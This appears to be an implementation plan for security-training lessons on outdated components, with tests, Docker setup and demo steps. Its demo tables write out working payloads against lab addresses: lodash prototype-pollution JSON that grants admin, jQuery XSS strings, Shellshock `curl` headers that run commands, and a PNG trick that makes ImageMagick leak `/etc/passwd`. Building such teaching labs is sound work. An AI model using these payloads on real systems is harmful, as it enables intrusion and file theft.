  - `attacker/advisories/snapshot.json`;
  - `attacker/tools/vulncheck.py`, `attacker/tools/png-profile.py`;
  - `test/unit/a06-snapshot.test.ts`.
- Modify:
  - `attacker/Dockerfile` (`COPY advisories /opt/advisories`, read-only like `/opt/wordlists`);
  - `test/unit/attacker-tools.test.ts`, `test/stack/attacker.test.ts`.

**Interfaces:**
- **`snapshot.json`:** `{ "snapshot": "2026-12-01", "sources": ["GitHub Advisory Database", "NVD"],
  "components": { "<name>": { "extractors": { "body": [regex], "script": [regex], "header": [regex] },
  "vulnerabilities": [ { "atOrAbove"?: v, "below": v, "identifiers": { "CVE": [...], "GHSA"?: [...] }, "severity":
  "low|medium|high|critical", "summary": "<one line>" } ] } } }`. Each regex has a `(?P<version>…)` group.
  - **jquery:**
    - extractors: script `jquery-(?P<version>\d+\.\d+\.\d+)(\.min)?\.js` and banner `/\*! jQuery v(?P<version>…)`;
    - CVE-2012-6708 (below 1.9.0), CVE-2015-9251 (1.4.0 to 3.0.0), CVE-2019-11358 (below 3.4.0), CVE-2020-11022
      (1.2 to 3.5.0), CVE-2020-11023 (1.0.3 to 3.5.0).
  - **lodash:**
    - extractor: body `^lodash (?P<version>…)` (notices);
    - CVE-2018-3721 (below 4.17.5), CVE-2018-16487 (below 4.17.11), CVE-2019-10744 (below 4.17.12), CVE-2020-8203
      (below 4.17.19), CVE-2021-23337 (below 4.17.21).
  - **bash:**
    - extractor: body `GNU bash (?P<version>\d+\.\d+\.\d+)`; versions compare as `4.3.<patch level>`;
    - CVE-2014-6271 (below 4.3.25), CVE-2014-7169 (below 4.3.26), CVE-2014-6277 and CVE-2014-6278 (below 4.3.27),
      CVE-2014-7186 and CVE-2014-7187 (below 4.3.28).
  - **imagemagick:**
    - extractor: body `^ImageMagick (?P<version>\d+\.\d+\.\d+-\d+)`;
    - CVE-2022-44268 and CVE-2022-44267 (`atOrAbove` 7.1.0-49, below the fixed release Task 1 confirmed, expected
      7.1.0-52).
  - Every range, CVE id and "fixed in" is checked against the GHSA or NVD entry while writing, and the test pins
    them. No other component is listed (R1).
- **`vulncheck.py <url>`** (`python3 -I`, standard library, at most 60 lines, so a lesson can `cat` it):
  - it fetches the URL, and its same-origin `<script src>` files (at most 10, 512 KiB each, 5 s each);
  - it fetches only `10.68.0.11:3000`, `10.68.0.12:3000` and `10.68.0.13:8080`, and refuses anything else in one
    line;
  - it runs every extractor and prints, per component found, `<name> <version>  (<where it was found>)`, then one
    line per matching advisory: `  <CVE>  <severity>  fixed in <below>  <summary>`; a found component with no match
    gets `  no known advisories`;
  - it ends with `advisory snapshot of <date>`;
  - its exit code is 0 either way.
- **`png-profile.py`** (`python3 -I`, standard library, at most 40 lines):
  - `make <out.png> <file to read> [--chunk tEXt|zTXt|iTXt]` writes an 8×8 grey PNG carrying a text chunk whose
    keyword is `profile` and whose text is the path (default `tEXt`), and prints `wrote <out> (<chunk> profile =
    <path>)`;
  - `read <in.png>` finds the `Raw profile type …` text chunk ImageMagick writes, inflates it, decodes the hex, and
    prints the file. With none, it prints `no profile in this image`.

- [ ] **Step 1: Failing tests.**
  - `a06-snapshot.test.ts`:
    - every component and CVE above is present with its range, and no other component is;
    - every extractor compiles in Python's `re` syntax (checked by running `python3 -I -c` over the file);
    - a fixture HTML with `jquery-3.4.1.min.js` yields exactly CVE-2020-11022 and CVE-2020-11023;
    - notices `lodash 4.17.10` yields CVE-2018-16487, CVE-2019-10744, CVE-2020-8203 and CVE-2021-23337, and not
      CVE-2018-3721;
    - `GNU bash 4.3.26` yields CVE-2014-6277, -6278, -7186 and -7187;
    - the tool refuses `http://example.com/`.
  - `attacker-tools.test.ts`: both tools are within their line budgets; `png-profile.py make` then `read` on a PNG
    holding a fake ImageMagick raw profile (a fixture) round-trips the text; `make --chunk zTXt` writes a valid zTXt
    (CRC checked).
  - `attacker.test.ts`: `/opt/advisories/snapshot.json` is read-only, and both tools run in the image.
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement. **Step 4:** `npm run check`; under the lock,
  `docker compose up -d --build --force-recreate --wait attacker`; `node --test test/stack/attacker.test.ts` → PASS.
- [ ] **Step 5: Commit** "A06 attacker tools: an offline advisory snapshot, vulncheck and png-profile".

### Task 3: The `a06` profile machinery and the A06 harness

**Files:**
- Modify:
  - `presenter/src/config.ts` (`OptionalService`, `optional`);
  - `presenter/src/health.ts` (`presenterProbes` includes `optional`);
  - `presenter/src/content/parse.ts` (`needs`, validated against a `needsAllowed` list passed from the config, a
    ContentError otherwise);
  - `presenter/src/app.ts` (probe `[target, "attacker", ...needs]`);
  - `presenter/src/views/variant.ts` (`notRunning(label, service, profile?)`, `startCommand`);
  - `test/containment/compose-config.test.ts` (read with `--profile a06`; `PROFILED`; the plain-config test; the
    no-`depends_on`-on-profiled test);
  - `test/stack/containment-runtime.test.ts` (converter in `RESETTABLE_NETWORKS` as `["nordvik"]`, expected only when
    running);
  - `.github/workflows/stack.yml` (`--profile a06` on up, logs and down);
  - `test/unit/lesson-quotes.test.ts` (`FENCE_LANGUAGES[".cgi"] = "bash"`, `[".json"] = "json"`; `A06` directories
    `["server-libraries", "client-libraries", "appliance-firmware", "image-processing"]`);
  - `test/unit/diff.test.ts` (a `.cgi` shebang line counts as code; `vulnerable.package.json` is picked before a
    `locks/` folder);
  - `test/stack/helpers.ts`;
  - `test/unit/demo-budget.test.ts` (nothing yet; each lesson task adds one).
- Create `test/unit/presenter-optional.test.ts`, `test/browser/a06-components.spec.ts` (an empty case table).

**Interfaces:**
- `interface OptionalService { name: string; label: string; profile: string; healthUrl: string }`.
- `startCommand(service: string, profile?: string): string` returns `docker compose up -d <service>` or
  `docker compose --profile <profile> up -d <service>`.
- `test/stack/helpers.ts` gains:
  - `requireService(name: string): Promise<void>` throws "start it with docker compose --profile a06 up -d
    converter" when the service's health check fails, so a missing converter fails loudly;
  - `resetA06Shop()` deletes `a06_reviews` rows with `seed = false`;
  - `resetA06Lodash()` posts the loopback hook through `inPortal` and expects `ok`;
  - `resetA06Portal()` calls `resetA01Portal()`, then `DELETE FROM a06_avatars`;
  - `a06Base(id, mode)`.

- [ ] **Step 1: Failing tests.**
  - `presenter-optional.test.ts`:
    - `needs: converter` parses; `needs: legacy` is a ContentError;
    - the variant page with the converter's probe down shows `docker compose --profile a06 up -d converter` in a
      Copy figure;
    - `/api/status` lists `converter`;
    - no `optional` name appears in any service's `resetWith`;
    - a reset of scope `all` with a fake resetter that knows no converter succeeds.
  - `compose-config.test.ts`:
    - `PROFILED` equals `{ converter: "a06" }` and no other service has `profiles`;
    - the plain config has every service but the converter;
    - no core service `depends_on` a profiled one.

    These fail until Task 7 adds the converter, so write them to accept an empty `PROFILED` today. Task 7 turns
    them strict.
  - The diff and lesson-quotes unit tests above.
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement. **Step 4:** `npm run check` → PASS.
- [ ] **Step 5: Commit** "A06 harness: optional services behind Compose profiles, the presenter's start hint, and test helpers".

### Task 4: `lodash-pollution`: a settings import that merges `__proto__`

**Story.** Account → "Import settings" takes the JSON that "Export settings" gives, so a customer can copy their
notification preferences between devices. The portal merges it into the stored settings with lodash's `merge`.
Vulnerable pins lodash 4.17.4. In Naive, after an audit, someone bumped it to 4.17.10, the version the old ticket
named. Fixed is 4.17.21. The back office checks `user.isAdmin`, and only administrators' flag objects have that
property set.

**Files:**
- `targets/portal/src/variants/lodash-pollution/`:
  - `{vulnerable,naive,fixed}.package.json` and `locks/<mode>/package-lock.json`;
  - `settings.ts` (the import, the page, and the back office check);
  - `child.ts` (the per-mode app);
  - `host.ts` (the supervisor and the proxy, mounted for the three modes in `variants/index.ts`);
  - `notices.ts`;
- `targets/portal/Dockerfile` (a stage running `npm ci --ignore-scripts --omit=dev` per mode into
  `/opt/lodash/<mode>`; the final image copies the three folders read-only);
- `targets/portal/src/server.ts` (the loopback hook);
- `content/A06/server-libraries/lodash-merge.md`;
- `test/stack/a06-lodash-pollution.test.ts`, `test/unit/portal-a06.test.ts`.

**Interfaces:**
- `startLodashHosts(modes: readonly Mode[], opts: { basePort: 3201 }): { router(mode): RequestHandler; respawnAll():
  Promise<void> }`. The proxy forwards method, path, headers and body, never follows redirects, and caps bodies at
  16 KiB.
- `child.ts <mode>` serves under `/v/lodash-pollution/<mode>`:
  - `login` (fields `customer`, `secret`);
  - `account` (preferences, the export box, and an import form with textarea `settings`; answers "Settings
    imported." or "That is not valid JSON.");
  - `admin` ("Back office · Customers", or a 403 "You do not have access to the back office.");
  - `third-party-notices.txt` (`lodash <version>` from the mode's installed `package.json`, then the MIT notice);
  - `healthz`;
  - the portal's 404.
- `settings.ts`: `importSettings(merge: Merge, stored: Prefs, text: string): Prefs` calls `merge(stored,
  JSON.parse(text))`. Its lines are quoted by the lesson: `merge(stored, JSON.parse(text))` and
  `if (!user.isAdmin) return forbidden(res);`. `currentUser` returns `{ name, displayName, ...(row.role === "admin" ?
  { isAdmin: true } : {}) }`.
- Mode files (the Fix diff): `"dependencies": { "lodash": "4.17.4" }` → `"4.17.10"` → `"4.17.21"`.
- Trace (`note`): `settings: imported keys <keys>` and `back office: opened by <customer>`.

**Demo fences** (17 in all, 7 distinct; `copy: 4`):

| part | kind | text | guide |
|---|---|---|---|
| V | attacker-terminal | `/opt/tools/vulncheck.py http://10.68.0.12:3000/v/lodash-pollution/vulnerable/third-party-notices.txt` | |
| V | victim | `anna.berg` | field `customer` |
| V | victim | `midsommar-pole-7` | field `secret`, submit `default` |
| V | victim | `{"__proto__":{"isAdmin":true}}` | field `settings`, submit `default` |
| V | victim-link | `admin` | Back office · Customers |
| N | attacker-terminal | vulncheck on `naive` (4.17.10, still in CVE-2018-16487's range) | |
| N | victim | `anna.berg` / `midsommar-pole-7` | 2 fences |
| N | victim | `{"__proto__":{"isAdmin":true}}` | as V |
| N | victim-link | `admin` | refused |
| N | victim-link | `account` | |
| N | victim | `{"constructor":{"prototype":{"isAdmin":true}}}` | field `settings`, submit `default` |
| N | victim-link | `admin` | Back office |
| F | victim | `anna.berg` / `midsommar-pole-7` | 2 fences |
| F | victim | `{"constructor":{"prototype":{"isAdmin":true}}}` | |
| F | victim-link | `admin` | refused |

- [ ] **Step 1: Failing tests** (`beforeEach(resetA06Lodash)`):
  - "vulnerable: vulncheck lists CVE-2018-3721; the `__proto__` import opens the back office for Anna and for
    Erik's fresh session";
  - "naive: vulncheck shows 4.17.10 with CVE-2018-16487; the `__proto__` import leaves the back office refused; the
    `constructor.prototype` import opens it";
  - "fixed: both refused; `{"newsletter":false}` shows Newsletter: off";
  - "pollution stays in its mode" (Review Focus 2);
  - "a killed child comes back, and its mode answers 503 meanwhile";
  - "the children listen on loopback only and have no child-process permission";
  - "every cookie's Path is the mode's base".
  - Unit tests: `importSettings` with a stub `merge`; the proxy refuses bodies over 16 KiB; the supervisor's backoff.
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement, marking the mode files (R11). Raise `demo-budget`'s count
  to 66 (R21). **Step 4:** `npm run check`; under the lock, rebuild the portal with `--force-recreate`, then
  `node --test test/stack/a06-lodash-pollution.test.ts` → PASS. Add the browser row (the Vulnerable import, then the
  back office heading, at 1280×800 and 1920×950).
- [ ] **Step 5: Commit** "A06 lodash pollution: a settings import that merges __proto__, one process per mode".

### Task 5: `jquery-xss`: the shop's product page on an old jQuery

**Story.** The product page's reviews load from `api/reviews` and are drawn by `reviews.js`. A `?review=<id>` link
scrolls to one review and highlights it. Reviews may use a little HTML. The server checks every review with a real
HTML parser and an allowlist, and stores it unchanged. Vulnerable ships jQuery 1.8.3, Naive 3.4.1 (the 2019 audit's
upgrade), and Fixed 3.7.1.

**Files:**
- `targets/shop/src/variants/jquery-xss/`:
  - `{vulnerable,naive,fixed}.ts` (each exports `jquery: VendorScript`);
  - `page.ts` (the product page, the review form, `api/reviews`, the sign-in);
  - `validate.ts` (the `parse5` allowlist);
- `targets/shop/src/public/a06/reviews.js` (the same in every mode);
- `targets/shop/Dockerfile` (a fetch stage checking `targets/shop/vendor/SHA256SUMS`; the final image gets
  `/app/vendor/jquery/`, served at `static/vendor/`);
- `targets/shop/package.json` (`parse5`, current);
- `targets/shop/db/init.sql` (`a06_reviews (id, scope, product, author, body, seed, created)`, with two seeded
  reviews per mode, one of them `<b>Warm and soft.</b> Bought two.`);
- `targets/shop/src/variants/index.ts`;
- `content/A06/client-libraries/jquery-html.md`;
- `test/stack/a06-jquery-xss.test.ts`, `test/unit/shop-a06.test.ts`.

**Interfaces:**
- `interface VendorScript { src: string; integrity: string }`. The page writes `<script src integrity
  crossorigin="anonymous">`.
- `validateReview(html: string): { ok: true } | { ok: false; reason: "Reviews may use bold, italics and pictures
  only." }` allows the tags and attributes in R7 and at most 2000 characters, and rejects comments and any other
  node.
- `reviews.js`:
  - `$.getJSON("api/reviews?product=…")`, then for each review `$("<li class=review>").attr("data-review",
    r.id).append(r.body)`;
  - then `var id = new URLSearchParams(location.search).get("review"); if (id) try { $('[data-review="' + id +
    '"]').addClass("highlight") } catch (e) {}`.
- The price element is `<p class="price">`.
- Trace (`note`): `reviews: stored review <id> by <customer>` and `reviews: refused a review by <customer>`.

**Demo fences** (12 in all, 6 distinct; `copy: 8`):

| part | kind | text |
|---|---|---|
| V | attacker-terminal | `/opt/tools/vulncheck.py http://10.68.0.11:3000/v/jquery-xss/vulnerable/products/wool-blanket` |
| V | victim-link | `products/wool-blanket?review=<img src=x onerror="document.querySelector('.price').textContent='Sold out: order at nordvik-outlet.example'">` |
| N | attacker-terminal | vulncheck on `naive` (3.4.1: CVE-2020-11022 and -11023 remain) |
| N | victim-link | the same link (nothing changes) |
| N | victim | `anna.berg` / `midsommar-pole-7` (2 fences, `customer`, `secret`; the sign-in returns to the product page) |
| N | victim | `<img src=x onerror="document.querySelector('.price').textContent='Sold out: order at nordvik-outlet.example'">` (field `body`, submit `default`; refused) |
| N | victim | ``<img alt="<x" title="/><img src=x onerror='document.querySelector(`.price`).textContent=`Sold out: order at nordvik-outlet.example`'>">`` (field `body`, submit `default`; the price changes) |
| F | victim-link | the link (nothing) |
| F | victim | sign-in (2), then the stored payload (the review shows as an image with alt text) |

- [ ] **Step 1: Failing tests** (`beforeEach(resetA06Shop)`). The landing is checked in the browser, so the stack
  test checks what the server does and the browser row checks the page:
  - stack: vulncheck's output per mode; each mode serves its jQuery file with the pinned sha256; the plain review is
    refused and the Kinugawa review is stored byte for byte in every mode; reviews and cookies are scoped to their
    mode;
  - browser (`a06-components.spec.ts`), for each mode in turn:
    - Vulnerable: the link sets `.price` to the text;
    - Naive: the link leaves the price; the stored review sets it;
    - Fixed: neither does, and `<b>Warm and soft.</b>` renders a `b` element;
  - unit: `validateReview` cases (the `onerror` img is refused, the Kinugawa form passes, a comment is refused,
    2001 characters are refused).
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement and mark the files. `demo-budget` → 67. **Step 4:**
  `npm run check`; under the lock, rebuild the shop; run the stack file and the browser rows → PASS.
- [ ] **Step 5: Commit** "A06 jQuery XSS: a review deep link on 1.8.3, a validated review rewritten by 3.4.1".

### Task 6: `shellshock-cgi`: the Fjordstore NAS's status script

**Story.** The Fjordstore NAS-2400 sits in Nordvik's server room. Its admin console's status panel is a Bash CGI, as
on many 2014-era appliances. Vulnerable runs the firmware's Bash 4.3, which was never patched. In Naive, the
vendor's September 2014 hotfix applied the first two Shellshock patches. Fixed is the current firmware, whose CGIs
run the OS's maintained Bash.

**Files:**
- `targets/intranet/src/variants/shellshock-cgi/`:
  - `{vulnerable,naive,fixed}.cgi`;
  - `nas.php` (the console page at `status`, which `app.php` routes);
- `targets/intranet/www/static/fjordstore.css`, `fjordstore.js` (fetches `cgi-bin/status.cgi`, draws it with
  `textContent`);
- `targets/intranet/data/fjordstore/` (`volumes.txt`, and `shares/hr/` with three file names, such as
  `payroll-2021-11.zip`, as small fake files);
- `targets/intranet/Dockerfile` (the Bash build stage of spike 1.1, its `SHA256SUMS`, copying `/opt/bash-4.3.0` and
  `/opt/bash-4.3.26` with mode `0555`, `a2enmod cgi`, and `chmod 0555` on the three CGIs);
- `targets/intranet/zz-nordvik.conf` (the `ScriptAliasMatch` and the `<Directory>`/`<FilesMatch>`);
- `targets/intranet/src/variants.php`;
- `content/A06/appliance-firmware/nas-shellshock.md`;
- `test/stack/a06-shellshock-cgi.test.ts`, `test/unit/intranet-conf.test.ts`.

**Interfaces:**
- Each CGI, below its shebang and header comment, is the same body:
  - `echo "Content-Type: text/plain; charset=utf-8"; echo`;
  - `echo "Fjordstore NAS-2400 · status"`;
  - `echo "Shell: GNU bash ${BASH_VERSION%%(*}"`;
  - `read -r up _ < /proc/uptime` and an uptime line;
  - `cat /var/www/data/fjordstore/volumes.txt`.

  It reads no request input. The lesson quotes the shebang lines and `echo "Shell: GNU bash ${BASH_VERSION%%(*}"`.
- `nas.php`: the page "Fjordstore NAS-2400 · Administration" (vendor header, Status panel, footer "Fjordstore OS"),
  loading `/static/fjordstore.js`, with `data-presenter-origin` and `frame.js` from the layout.
- Trace: **none for the CGI.** A trace call inside the CGI would add code to the mode files that a payload could
  also fake. `nas.php` posts `nas: console opened`. The lesson says the terminal is the evidence, and the backlog
  records this as an accepted item.

**Demo fences** (11 in all, 5 distinct):

| part | kind | text |
|---|---|---|
| V | victim-link | `status` (the console; the panel shows `Shell: GNU bash 4.3.0`) |
| V | attacker-terminal | `/opt/tools/vulncheck.py http://10.68.0.13:8080/v/shellshock-cgi/vulnerable/cgi-bin/status.cgi` |
| V | attacker-terminal | `curl -s -A '() { :; }; echo Content-Type: text/plain; echo; id' http://10.68.0.13:8080/v/shellshock-cgi/vulnerable/cgi-bin/status.cgi` |
| V | attacker-terminal | the same with `ls -l /var/www/data/fjordstore/shares/hr` |
| N | attacker-terminal | vulncheck on `naive` (4.3.26: CVE-2014-6277, -6278, -7186, -7187) |
| N | attacker-terminal | the classic `id` payload (the normal status comes back) |
| N | attacker-terminal | `curl -s -A '() { _; } >_[$($())] { echo Content-Type: text/plain; echo; id; }' …/naive/cgi-bin/status.cgi` |
| N | attacker-terminal | the same with the `ls` |
| F | attacker-terminal | vulncheck on `fixed` (no known advisories), the classic payload, the CVE-2014-6278 payload (3 fences) |

- [ ] **Step 1: Failing tests:**
  - stack:
    - "vulnerable: the status page shows `GNU bash 4.3.0`; the classic payload's body starts with `uid=33(www-data)`;
      the `ls` lists `payroll-2021-11.zip`";
    - "naive: the classic payload returns `Fjordstore NAS-2400 · status` first; the CVE-2014-6278 payload returns
      `uid=33`";
    - "fixed: both return the normal status, and the page lists `Volume 1`";
    - "only the three CGI paths execute" (Review Focus 5);
    - "/bin/bash is 5.x and no PHP lesson's shell is /opt/bash" (R6);
  - unit: `zz-nordvik.conf` maps exactly the three paths; no file but the two mode files names `/opt/bash-`; each
    `.cgi` has a shebang on line 1 and the marker on line 2 (vulnerable, naive).
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement. `demo-budget` → 68. **Step 4:** `npm run check`; under
  the lock, rebuild the intranet; the stack file and the browser row (the console's status panel in the Victim pane)
  → PASS.
- [ ] **Step 5: Commit** "A06 Shellshock: the Fjordstore NAS's Bash CGI, unpatched and half-patched".

### Task 7: The converter service and `imagemagick-file-read`

**Story.** Account → Profile picture: the portal sends the uploaded PNG to Nordvik's image service, which makes a
96×96 thumbnail with ImageMagick. Vulnerable runs 7.1.0-49. In Naive, after the 2023 write-up, the team strips tEXt
chunks before converting. Fixed upgrades ImageMagick.

**Files:**
- `targets/converter/`:
  - `Dockerfile` (the build stages of spike 1.6, then a runtime on the same pinned base with only `libpng16` and
    `zlib`, `/opt/imagemagick-<ver>`, `policy/policy.xml`, `media-store.ini` written by `RUN printf` with
    `secret-scan:allow`, `USER node`);
  - `package.json`, `SHA256SUMS`;
  - `src/server.ts`, `src/png-chunks.ts`, `src/convert.ts`;
  - `src/variants/imagemagick-file-read/{vulnerable,naive,fixed}.ts`, `index.ts`;
- `docker-compose.yml` (the `converter` service per Global Constraints, `profiles: ["a06"]`; the portal's
  `CONVERTER_URL`; the `nordvik` comment);
- `.github/dependabot.yml` (`/targets/converter`);
- `targets/portal/src/variants/imagemagick-file-read/` (`index.ts`, `avatar.ts`: the account page, `api/avatar`,
  `account/avatar.png`, `third-party-notices.txt` from the converter's `/version/<mode>`);
- `targets/portal/src/public/a06/avatar.js`;
- `targets/portal/db/init.sql` (`a06_avatars (scope, customer, png bytea CHECK (octet_length(png) <= 65536), PRIMARY
  KEY (scope, customer))`);
- `presenter/src/config.ts` (the converter in `optional`);
- `test/containment/compose-config.test.ts` (`MEMBERSHIP`, `FIXED_IPS` `converter: 10.68.0.17`, `NEW_LIMITS`
  `converter: ["192m", 32]`, `PROFILED` strict);
- `content/A06/image-processing/imagemagick-profile.md`;
- `test/stack/a06-converter.test.ts`, `test/stack/a06-imagemagick-file-read.test.ts`, `test/unit/png-chunks.test.ts`.

**Interfaces:**
- `interface ConvertMode { magick: string; scrub: readonly ("tEXt" | "zTXt" | "iTXt")[] }`. The lesson quotes the
  mode lines:
  - vulnerable: `magick: "/opt/imagemagick-7.1.0-49/bin/magick", scrub: []`;
  - naive: `magick: "/opt/imagemagick-7.1.0-49/bin/magick", scrub: ["tEXt"]`;
  - fixed: the current version's path, `scrub: []`.
- `png-chunks.ts`:
  - `checkPng(buf: Buffer): { ok: true; width; height } | { ok: false; reason }` (signature, IHDR first, at most 64
    chunks, 2048×2048, 512 KiB);
  - `dropChunks(buf: Buffer, types: readonly string[]): Buffer`.
- `convert.ts`: `thumbnail(mode: ConvertMode, png: Buffer): Promise<Buffer>` runs `execFile(mode.magick, [in,
  "-resize", "96x96", out])` in a fresh `/tmp/job-<random>` that is always removed, with the env `{ PATH:
  "/usr/bin:/bin", HOME: "/tmp", MAGICK_CONFIGURE_PATH: "/opt/converter/policy" }`, a 5 s timeout and a 1 MiB output
  cap; at most 2 jobs at once and 8 queued (then 503).
- Server: `POST /convert/<mode>` (`CONVERTER_CLIENTS` only, `image/png`), `GET /version/<mode>`
  (`ImageMagick <x.y.z-n>`, read once at start from `magick -version`), and `GET /healthz`.
- Portal: `PUT`/`POST api/avatar` (signed in, `image/png`, 512 KiB) answers "Profile picture updated." or "The image
  service is not running." (503); `account/avatar.png`; the Account page shows the thumbnail.

**Demo fences** (17 in all, 6 distinct; terminal only, R14):

| part | kind | text |
|---|---|---|
| V | attacker-terminal | `/opt/tools/vulncheck.py http://10.68.0.12:3000/v/imagemagick-file-read/vulnerable/third-party-notices.txt` |
| V | attacker-terminal | `/opt/tools/png-profile.py make ~/avatar-vulnerable.png /etc/passwd` |
| V | attacker-terminal | `/opt/tools/portal-login.py imagemagick-file-read/vulnerable anna.berg midsommar-pole-7` |
| V | attacker-terminal | `curl -s -b ~/vulnerable.jar -H 'Content-Type: image/png' --data-binary @$HOME/avatar-vulnerable.png http://10.68.0.12:3000/v/imagemagick-file-read/vulnerable/api/avatar` |
| V | attacker-terminal | `curl -s -b ~/vulnerable.jar -o ~/thumb-vulnerable.png http://10.68.0.12:3000/v/imagemagick-file-read/vulnerable/account/avatar.png && /opt/tools/png-profile.py read ~/thumb-vulnerable.png` |
| N | attacker-terminal | vulncheck, make (tEXt, `/etc/passwd`), login, upload, read ("no profile in this image") (5) |
| N | attacker-terminal | `/opt/tools/png-profile.py make ~/avatar-naive.png /srv/converter/media-store.ini --chunk zTXt`, upload, read (the key) (3) |
| F | attacker-terminal | login, make (zTXt, the `.ini`), upload, read ("no profile in this image") (4) |

- [ ] **Step 1: Failing tests** (`before(requireService("converter"))`, `beforeEach(resetA06Portal)`):
  - `a06-converter.test.ts`:
    - `/convert/*` from the attacker box and from the presenter are refused;
    - oversize, oversized-dimension, non-PNG and SVG inputs are refused before `magick` runs (no `job-` folder is
      left behind);
    - `/version/<mode>` gives the pinned versions;
    - three parallel jobs: two run, and the third waits;
    - the converter's process environment holds no `DB_`, `PORTAL` or `TRACE` value.
  - Lesson:
    - "vulnerable: vulncheck lists CVE-2022-44268; the thumbnail holds `root:x:0:0`";
    - "naive: the tEXt image gives no profile; the zTXt image gives `DEMO-MEDIA-STORE-KEY-NOT-REAL`";
    - "fixed: no profile; a plain PNG becomes 96×96";
    - "avatars are scoped per mode";
    - "with the converter stopped, the upload answers 503 The image service is not running., and Reset everything
      succeeds" (stops and restarts the converter itself, under the lock).
  - Containment: the converter's hardening, address and limits; `PROFILED` strict; the portal has no `depends_on`
    on it.
  - Unit: `png-chunks` (CRCs intact after a drop, the 64-chunk and size caps).
- [ ] **Step 2:** run them → FAIL. **Step 3:** implement and mark the files. `demo-budget` → 69. **Step 4:**
  `npm run check`; under the lock, `docker compose --profile a06 up -d --build --force-recreate --wait converter
  portal`; run the three stack files → PASS. Add the browser row: Anna's Account page shows the thumbnail and the
  presenter's not-running hint appears with the converter stopped.
- [ ] **Step 5: Commit** "A06 ImageMagick: an avatar converter whose thumbnails carry the files it reads".

### Task 8: Every Fixed against every payload, and the pins sweep

**Files:** Create `test/stack/a06-fixed-matrix.test.ts` and `test/stack/a06-pins.test.ts`. Modify Fixed files only
for what they find.

- [ ] **Step 1: Write them.**
  - Matrix: for each lesson, run its own Vulnerable and Naive payloads against its Fixed mode. Each answer is the
    Fixed refusal, and the legitimate use from Review Focus 4 still works.
  - Cross-cutting sweep over every Fixed base: vulncheck prints "no known advisories" for every component it finds,
    and no answer contains `uid=`, `root:x:0:0`, `DEMO-` or "Back office · Customers" for Anna.
  - Pins: Review Focus 1.
  - `test/unit/a06-pins.test.ts` (R16).
- [ ] **Step 2:** run them. A failure is a Fixed bug: write a failing test in the variant's own file, fix it, then
  re-run the variant and the matrix.
- [ ] **Step 3:** `semgrep scan --config p/default --severity ERROR --error --metrics off` on the A06 folders → no
  findings. With `--disable-nosem`, every reported line is a marked line, with its rule id.
- [ ] **Step 4: Commit** "A06: every Fixed mode refuses every lesson's payload, and the pins hold".

### Task 9: Docs, standards, screenshots and the whole suite

**Files:**
- `README.md`:
  - the four A06 lessons;
  - the `a06` profile (`docker compose --profile a06 up -d --build --wait`, or `COMPOSE_PROFILES=a06`) and what the
    presenter shows without it;
  - the converter's settings (`CONVERTER_LISTEN`, `CONVERTER_CLIENTS`, the portal's `CONVERTER_URL`, with defaults);
  - a screenshot grid with captions: the back office after the import, the shop's rewritten price, the NAS status
    panel, Anna's avatar page.
- `CHANGELOG.md`: under Unreleased, "A06 Vulnerable and Outdated Components: 4 lessons", the `a06` profile, the
  converter, and the attacker's offline advisory snapshot.
- `CLAUDE.md`:
  - Status (A06 live, one line per lesson; `log4shell` paused);
  - Commands (`--profile a06`);
  - Layout (`targets/converter`, the lodash children, the CGI mode files, `needs:`, the A06 lesson-quotes
    directories);
  - Network layout (converter `10.68.0.17:4100`, fixed addresses `.10`–`.17` and `.20`);
  - the A06 rules (R6, R9, R12, R16).
- `SECURITY.md`:
  - the converter in the trust-boundaries table;
  - the old Bash binaries and who runs them;
  - the lodash children and their permission flags;
  - the advisory snapshot being data, not code.
- `docs/backlog.md`:
  - `log4shell` stays;
  - any lesson paused under R19;
  - accepted items: no trace event from the CGI; the stage cannot upload a file (R14); the snapshot is dated and
    covers four components only.
- `.claude-standards`: each new vulnerable file and its Semgrep result, the audit waivers (R16), and the
  JSON/shebang marker forms.
- `docs/screenshots/*`. **No version bump** (R20).

- [ ] **Step 1:** Semgrep on the whole repo → no findings.
- [ ] **Step 2:** `npm run check`. Then, holding the lock (R22) and with no presenter tab open:
  `docker compose --profile a06 down && docker compose --profile a06 up -d --build --wait && npm run test:stack &&
  npm run test:browser` → all PASS. Also `docker compose up -d --wait` without the profile, and check that the
  presenter's imagemagick page shows the hint. Note the added build time (two Bash builds, two ImageMagick builds)
  and say that the shared stack now runs a06's images.
- [ ] **Step 3:** Retake the screenshots (1280 px, light theme) and update the README grid.
- [ ] **Step 4:** Present each A06 lesson once on the stage in Chromium at 1280×800 and 1920×950: the Vulnerable
  part end to end, then the fix slide (each shows a version diff). Then Naive and Fixed on the lesson page. Watch
  `docker stats converter portal` during the uploads.
- [ ] **Step 5: Commit** "Document the A06 Vulnerable and Outdated Components lessons".

---

## Owner decisions (flagged, not decided)

Nothing here widens containment, and nothing built depends on these.

- **O1. `log4shell`** stays paused (docs/backlog.md). This plan leaves room for it: the `a06` profile and `needs:`
  are generic. It does not plan it.
- **O2. Moving A05's `storage` and A10's services behind profiles** is out of scope, as the design says. With R15 in
  place, it is a config change plus `needs:` lines.
- **Carried over, unchanged:** the four paused A03 lessons; A02's O1; A07's question about ports 8081–8083. A06's
  server-side fences use `nordvik` addresses and do not depend on the answer.
